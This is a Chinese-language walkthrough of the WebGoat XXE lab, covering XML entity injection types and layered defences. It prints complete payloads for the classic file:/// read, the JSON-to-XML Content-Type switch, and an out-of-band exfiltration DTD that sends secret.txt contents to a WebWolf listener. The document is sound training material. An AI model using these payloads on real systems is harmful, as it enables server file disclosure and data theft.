# A5 - XXE（XML 外部實體注入）

## 觀念概述

> **註**：本章節範例中出現的 `kao404` 為靶場測試帳號名稱，實際操作時請替換為各自登入的帳號名稱。

**XXE（XML External Entity Injection，XML 外部實體注入）** 是一種針對應用程式解析 XML 輸入時的注入攻擊手法。雖然原理與 SQL Injection（SQL 注入）同樣屬於「惡意資料被解析器當作指令執行」，但 XXE 利用的是 XML 檔案格式本身的外部資源引用特性。

### 什麼是 XML？

**XML（Extensible Markup Language，可擴展標記語言）** 是一種用來儲存與傳輸結構化資料的純文字格式。與負責「網頁視覺呈現」的 HTML 不同，XML 專注於「描述資料本身的結構與意義」，並允許開發者自訂標籤（Tag）來建立樹狀階層資料。在現代 Web 開發中，雖然輕量化的 JSON 已成為主流，但 XML 仍廣泛應用於企業級系統（如 SOAP API、SAML 單一登入、系統設定檔與 Office 文件底層）。

### 什麼是 XXE？

XML 具備一項關鍵特性：允許使用者在文件開頭的 `<!DOCTYPE>` 區塊中自訂「實體（Entity）」（概念類似程式語言中的變數或巨集定義），後續文件只要引用該實體名稱，XML 解析器就會自動展開並代入其值。

安全漏洞就出在**外部實體（External Entity）**的定義過於自由——攻擊者可以透過 `SYSTEM` 關鍵字指定檔案路徑或網址，強迫後端 XML 解析器去讀取該位置並將內容載入 XML 中。由於這個路徑不僅限於伺服器本地檔案系統，還能發起跨網域連線，因此攻擊者只要利用 Burp Suite 攔截並竄改請求封包，就能命令伺服器讀取內部敏感檔案（如 `/etc/passwd`），或誘使伺服器主動連線至攻擊者架設的外部監聽伺服器。

---

### XXE 三大攻擊類型

依據後端是否回傳解析結果或報錯細節，XXE 主要分為以下三類：

#### 1. Classic XXE（傳統回顯型 / In-band XXE）
* **觸發前提**：後端解析 XML 後，會將某個標籤的內容**直接渲染並回傳**在 HTTP 回應中（例如留言板回顯評論內容、個人資料頁面顯示使用者名稱）。
* **運作原理**：在 XML 頂部的 `<!DOCTYPE>` 區塊內宣告一個一般外部實體（General External Entity），利用 `SYSTEM` 關鍵字搭配 `file://` 協定指向伺服器本地檔案，再於會回顯的 XML 標籤中引用該實體（`&xxe;`）。解析器展開實體後，檔案內容便會隨正常回應一併輸出。

#### 2. Error-based XXE（報錯型 XXE）
* **觸發前提**：應用程式在正常情況下不會回顯 XML 標籤的值，但後端**未關閉詳細錯誤訊息**，當 XML 解析器發生語法或檔案讀取異常時，會將完整的 Exception 堆疊或錯誤細節直接回傳至前端。
* **運作原理**：透過**參數實體（Parameter Entities，以 `%` 宣告與引用）**，將目標敏感檔案的內容讀取出來後，動態拼接到一個「不存在的檔案路徑」或「無效的 URL」中。當解析器嘗試載入該路徑並觸發 `FileNotFoundException` 或 URI 格式錯誤時，就會連帶把檔案內容印在報錯訊息裡。

#### 3. Blind / Out-of-Band XXE（盲注型 / 帶外通道 XXE）
* **觸發前提**：HTTP 回應完全不回顯任何資料，也沒有任何錯誤訊息（純盲注環境），但目標伺服器允許向外發起連線（如 HTTP、FTP 或 DNS 請求）至攻擊者控制的監聽伺服器（例如 WebWolf 或 Burp Collaborator）。
* **運作原理**：由於 XML 規範限制不允許在內部 DTD 子集中直接將參數實體嵌入另一個實體定義內，因此必須採用「兩段式攻擊」——先透過內部 DTD 載入攻擊者伺服器上的**外部惡意 DTD**，再由該外部 DTD 利用參數實體讀取本地檔案，並將內容作為 URL 查詢參數（Query String）發送 HTTP 請求回傳給攻擊者。

---

### XXE 縱深防禦四層架構

| 防禦層級 | 具體實作與設定方式 | 解決的安全風險 |
| :--- | :--- | :--- |
| **1. 徹底禁用 DTD 與外部實體** | 依據各語言 XML 解析器規範，將 `disallow-doctype-decl` 設為 `true`，並關閉 `external-general-entities` 與 `external-parameter-entities` | 從根源阻斷 Classic、Error-based、Blind XXE 以及 Billion Laughs DoS 攻擊。 |
| **2. 嚴格限制 API 內容協商** | 在路由層明確指定只接受的格式（如 Spring 加上 `consumes = "application/json"`），對非預期的 `application/xml` 回傳 `415 Unsupported Media Type` | 封死現代 REST 框架自動啟用 XML 解析器帶來的非預期側門通道。 |
| **3. 停用詳細錯誤回顯** | 關閉生產環境的詳細 Stack Trace 輸出，統一回傳通用錯誤代碼 | 防止攻擊者利用 Error-based XXE 探測 XML 標籤結構或偷渡檔案內容。 |
| **4. 網路層出口限制（Egress Filtering）** | 限制應用伺服器對外發起非必要的主動 HTTP / FTP 連線，並封鎖存取雲端中繼資料服務（`169.254.169.254`） | 降低 Blind XXE 帶外資料傳輸與 SSRF 內網橫向移動的危害範圍。 |

---

## 實戰題目解析

### 第四題：Classic XXE 讀取伺服器根目錄

* **目標**：在圖片留言功能中利用 XXE 列出伺服器檔案系統的根目錄。
* **發現**：
  * **不可直接在網頁輸入框貼上 Payload**：在 SQL Injection 中我們常直接在輸入框填入指令截斷原查詢；但此處前端 JavaScript 會自動將輸入文字包裹在 `<comment><text>...</text></comment>` 內並轉義特殊字元。若強行貼入 `<?xml ...?><!DOCTYPE ...>`，會導致 XML 宣告出現在 `<text>` 標籤內部，並非合法的宣告位置。
  * **正確做法**：必須透過 Burp Suite 攔截請求，在 XML 文件最頂部插入 `<!DOCTYPE>` 宣告。在 Java XML 解析器中，將 `file://` 指向資料夾路徑（Linux 為 `file:///`，Windows 為 `file:///C:/`）即可列出該目錄下的所有檔案與資料夾名稱。
* **做法**：使用 Burp Suite 攔截留言送出封包並找到 XML 區塊，修改其外部實體定義讓後端回傳伺服器根目錄清單。
* **通關封包（Burp Suite 替換完整 Body）**：

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY xxe SYSTEM "file:///">
]>
<comment>
  <text>&xxe;</text>
</comment>
```

---

### 第七題：Content-Type 切換攻擊（JSON 端點轉 XML 解析）

* **目標**：針對預設接收 JSON 的現代 REST API 端點發動 XXE 攻擊。
* **原理**：許多現代後端框架（如 Spring Boot）只要專案依賴庫中引入了 XML 處理套件（如 Jackson XML），就會根據 HTTP 請求標頭中的 `Content-Type` 自動切換對應的解析器。開發者雖只設計了 JSON 前端，卻未在路由層封鎖 XML 格式，導致攻擊者可透過修改標頭繞過限制。
* **做法**：
  1. 攔截正常發出的 `POST` 請求。
  2. 將請求標頭中的 `Content-Type: application/json` 修改為 **`Content-Type: application/xml`**。
  3. 將 Body 的 JSON 資料替換為與第四題相同的 XXE XML Payload，送出後伺服器便會改以 XML 解析器處理並回傳敏感檔案內容。

---

### 第十一題：Blind / Out-of-Band XXE（盲注外帶資料）

* **目標**：讀取 WebGoat 伺服器上的 `/home/webgoat/.webgoat-2025.3//XXE/帳號名稱/secret.txt`，並透過 WebWolf 外帶出來。
* **原理**：利用 XML 解析器支援從外部網址載入 DTD 定義的特性，在攻擊者控制的伺服器託管一份惡意 DTD 腳本，再透過修改請求封包誘使目標伺服器載入該腳本，進而讀取本地機密檔案並將檔案內容夾帶在 URL 參數中發送請求回傳給攻擊者。
* **做法**：
  1. **建立並託管 `attack.dtd`**：
     將以下內容存為 `attack.dtd` 並上傳至 WebWolf 的 **Files** 分頁（注意避免 Windows 隱藏副檔名導致變成 `.dtd.txt`；若使用 `.dtd.txt`，後續引用網址需同步一致）。檔案內容利用 `&#x25;`（`%` 的十六進位實體編碼）延遲展開內層參數實體，將讀到的檔案內容拼接到 `/landing` 的查詢參數 `text` 中：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!ENTITY % file SYSTEM "file:///home/webgoat/.webgoat-2025.3//XXE/kao404/secret.txt">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM '[http://127.0.0.1:9090/WebWolf/landing?text=%file](http://127.0.0.1:9090/WebWolf/landing?text=%file);'>">
%eval;
%exfiltrate;
```

  2. **觸發外部 DTD 載入**：
     攔截 `POST /WebGoat/xxe/blind` 請求，替換 Body 如下並放行（此步驟網頁僅會顯示 `test`，不會直接回顯檔案內容）：

```xml
<?xml version="1.0"?>
<!DOCTYPE comment [
  <!ENTITY % remote SYSTEM "[http://127.0.0.1:9090/files/kao404/attack.dtd](http://127.0.0.1:9090/files/kao404/attack.dtd)">
  %remote;
]>
<comment>
  <text>test</text>
</comment>
```

  3. **收取機密並完成驗證**：
     前往 WebWolf 的 **Incoming requests（連入請求）** 查看 `/WebWolf/landing` 的 `GET` 紀錄，從 `uri` 參數中取得外帶回來的密文（例如 `WebGoat%208.0%20rocks...%20(XUimuTSXSZ)`），將 `%20` 還原為空白字元後貼回第 11 關留言板送出即可通關。
